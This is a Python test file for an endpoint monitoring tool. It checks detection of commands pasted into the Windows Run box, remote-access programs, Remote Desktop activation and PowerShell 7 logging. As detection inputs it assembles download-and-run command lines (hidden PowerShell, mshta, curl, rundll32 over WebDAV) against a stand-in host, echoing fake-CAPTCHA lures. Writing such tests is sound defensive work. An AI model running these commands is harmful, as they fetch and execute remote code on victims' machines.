# SPDX-License-Identifier: LicenseRef-PolyForm-Strict-1.0.0
# Copyright (c) 2026 Utsha Basak
"""What Windows knows already and nobody read (step 84a): the Run window, programs for remote
access, Remote Desktop, and PowerShell 7. Commands are put together while the test runs (R9)."""

import threading
from datetime import UTC, datetime, timedelta
from pathlib import Path

import pytest

from prohori.endpoint.audit import AuditLog, MemoryKeyStore, read_records
from prohori.endpoint.lookback.places import Autostart, Place, Places
from prohori.endpoint.os import FakeOS, ProcessEntry
from prohori.endpoint.scenario import builtin
from prohori.endpoint.sensors.channels import CHANNELS
from prohori.endpoint.service import ServiceCore
from prohori.endpoint.service.pastewatch import PasteWatch, is_suspicious
from prohori.endpoint.service.remotewatch import RemoteWatch
from prohori.endpoint.service.startupwatch import Look
from prohori.parsers.windows import WindowsRecord, to_event
from prohori.schema import Event

NOW = datetime(2026, 12, 25, 9, 0, tzinfo=UTC)
SHELL = "power" + "shell"
SITE = "https:" + "//files.example/a"


@pytest.mark.parametrize(
    ("text", "odd"),
    [
        (f"{SHELL} -w hidden {SITE}", True),
        (f"ms{'hta'} {SITE}", True),
        (f"cmd.exe /c {'cu' + 'rl'} {SITE} -o x # I am not a robot", True),
        (f"C:\\Windows\\System32\\{SHELL}.exe  # verification id 1234", True),
        (r"run" + r"dll32 \\files.example@80\share\a.dll,x", True),
        ("notepad", False),
        ("cmd", False),
        (SHELL, False),
        ("cmd /k ipconfig", False),
        (SITE, False),
        ("C:\\Users\\me\\Documents\\cmd notes", False),
        ("\\\\server\\share", False),
        ("ssh me@server", False),
        ("appwiz.cpl", False),
    ],
)
def test_which_commands_are_odd(text: str, odd: bool) -> None:
    assert is_suspicious(text) is odd


def test_only_new_and_odd_commands_are_told() -> None:
    lists = {"RunMRU:a": f"{SHELL} {SITE} old", "TypedPaths:url1": "C:\\Users"}
    watch = PasteWatch(lambda: lists, lambda: NOW)
    assert watch.poll(NOW) == []  # typed before Prohori began
    lists["RunMRU:b"] = "notepad"
    lists["TypedPaths:url2"] = f"{SHELL}   -w hidden\t{SITE}"
    assert watch.poll(NOW + timedelta(seconds=1)) == []  # not every tick
    (event,) = watch.poll(NOW + timedelta(seconds=2))
    assert event.process is not None
    assert event.process.command_line == f"{SHELL} -w hidden {SITE}"
    assert watch.poll(NOW + timedelta(seconds=4)) == []
    lists["RunMRU:c"] = f"{SHELL} {SITE} " + "x" * 900
    (event,) = watch.poll(NOW + timedelta(seconds=6))
    assert event.process is not None
    assert len(event.process.command_line or "") == 300


def test_lists_that_cannot_be_read_end_nothing() -> None:
    def refuse() -> dict[str, str]:
        raise PermissionError

    watch = PasteWatch(refuse, lambda: NOW)
    assert watch.poll(NOW) == []
    assert (watch.failed, watch.known) == (1, None)


class Rig:
    def __init__(self, folder: Path) -> None:
        self.machine, self.folder = FakeOS(), folder
        self.typed: dict[str, str] = {}
        self.places = Places(remote_desktop=False)
        self.start()

    def start(self) -> None:
        keys = MemoryKeyStore(b"w" * 32)
        self.log = AuditLog(self.folder, clock=self.machine.now, keys=keys, fsync=False)
        self.core = ServiceCore(
            self.machine,
            self.log,
            builtin(),
            pasted=lambda: self.typed,
            startup=lambda: Look(self.places),
        )
        self.core.start()

    def restart(self) -> None:
        self.core.on_stop("test")
        self.log.close()
        self.start()

    def look(self) -> None:
        self.machine.advance(1800)
        assert self.core.startup_watch is not None
        self.core.startup_watch.run("every")

    def rules(self) -> list[str]:
        return [a["rule"] for a in self.core.recent]

    def products(self) -> set[str] | None:
        return self.core.remote_watch.known

    def run(self, program: str) -> None:
        self.machine.start_process(program)
        self.core.feed(self.machine.take_events())
        self.machine.advance(1)


@pytest.fixture
def rig(tmp_path: Path) -> Rig:
    return Rig(tmp_path)


def test_a_pasted_command_is_an_alert_and_nothing_else_is_written_down(rig: Rig) -> None:
    rig.core.tick()
    rig.typed["RunMRU:a"] = "my secret note"
    rig.typed["RunMRU:b"] = f"{SHELL} -w hidden {SITE}"
    rig.machine.advance(3)
    rig.core.tick()
    assert rig.rules() == ["PRH-WIN-028"]
    rig.log.close()
    assert "my secret note" not in str(list(read_records(rig.folder)))


def test_remote_access_is_told_the_first_time_only(rig: Rig) -> None:
    here, new = (
        "C:\\Program Files\\TeamViewer\\TeamViewer.exe",
        "C:\\Users\\me\\Downloads\\AnyDesk.exe",
    )
    rig.machine.start_process(here)
    rig.machine.take_events()
    assert rig.products() is None
    rig.run(here)  # what ran before is not known yet, so nothing is said
    rig.core.remote_watch.seed(rig.machine.processes())
    assert rig.products() == {"TeamViewer"}
    rig.run(here)
    assert "PRH-WIN-027" not in rig.rules()
    rig.run(new)
    rig.run(new)
    assert rig.rules().count("PRH-WIN-027") == 1
    rig.restart()
    rig.core.remote_watch.seed([])
    rig.run(new)
    rig.run("C:\\Tools\\editor.exe")
    assert "PRH-WIN-027" not in rig.rules()
    rig.log.close()


def test_a_renamed_program_for_remote_access_is_told(rig: Rig) -> None:
    renamed, other = "C:\\Users\\me\\Downloads\\update.exe", "C:\\Tools\\editor.exe"
    rig.machine.makers_names[renamed.lower()] = ("AnyDesk", "AnyDesk Software GmbH")
    rig.machine.makers_names[other.lower()] = ("Editor for TeamViewer",)  # only names it
    rig.core.remote_watch.seed([])
    rig.run(other)
    assert "PRH-WIN-027" not in rig.rules()
    rig.run(renamed)
    rig.run("C:\\Users\\me\\Downloads\\AnyDesk.exe")
    assert rig.rules().count("PRH-WIN-027") == 1
    assert rig.products() == {"AnyDesk"}
    rig.log.close()


def test_sysmon_tells_the_makers_names() -> None:
    watch = RemoteWatch(lambda _data: None, lambda: NOW)
    watch.seed([])
    event = Event.model_validate(
        {
            "timestamp": NOW,
            "log_source": "sysmon",
            "event": {"action": "process.created", "category": "process", "outcome": "success"},
            "process": {"pid": 7, "name": "help.exe", "executable": "C:\\x\\help.exe"},
            "extra": {"original_file_name": "winvnc.exe", "product": "UltraVNC"},
            "raw": "x",
        }
    )
    first = watch.feed([event])[1]
    assert (first.extra["product"], first.extra["named"]) == ("VNC", "help.exe")


def test_a_list_that_comes_after_the_stop_writes_nothing(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    rig = Rig(tmp_path)
    go = threading.Event()
    listed = rig.machine.processes

    def slow() -> list[ProcessEntry]:
        go.wait(10)
        return listed()

    monkeypatch.setattr(rig.machine, "processes", slow)
    rig.core._list_processes(first=False)
    rig.core.on_stop("test")
    before = rig.log.seq
    go.set()
    rig.core.wait_for_processes(10)
    assert rig.log.seq == before
    assert rig.products() is None
    rig.log.close()


def test_remote_desktop_switched_on_is_told(rig: Rig) -> None:
    rig.look()
    rig.look()
    assert rig.rules() == []
    rig.places = Places(remote_desktop=None)  # could not be read
    rig.look()
    rig.places = Places(remote_desktop=True)
    rig.look()
    rig.look()
    assert rig.rules() == ["PRH-WIN-025"]
    rig.places = Places(remote_desktop=False, autostarts=[Autostart(Place.TASK, "x", "x.exe")])
    rig.look()
    rig.places = Places(remote_desktop=True)
    rig.look()
    assert rig.rules() == ["PRH-WIN-025"] * 2
    rig.log.close()


def test_a_pc_where_it_was_on_already_is_quiet(tmp_path: Path) -> None:
    made = Rig(tmp_path)
    made.places = Places(remote_desktop=True)
    made.look()
    made.look()
    assert made.rules() == []
    made.log.close()


def test_script_blocks_of_powershell_7() -> None:
    record = WindowsRecord(
        event_id=4104,
        timestamp=NOW,
        provider="PowerShellCore",
        channel="PowerShellCore/Operational",
        data={"ScriptBlockText": "Get-Date", "ScriptBlockId": "1", "MessageNumber": "1"},
    )
    event = to_event(record, raw="made up", position="1")
    assert event is not None
    assert event.event.action == "powershell.script_block"
    assert event.log_source == "windows-powershell"
    assert event.script is not None
    assert event.script.text == "Get-Date"
    (channel,) = [c for c in CHANNELS if c.name == "PowerShellCore/Operational"]
    assert not channel.always_present
    assert "4104" in channel.query
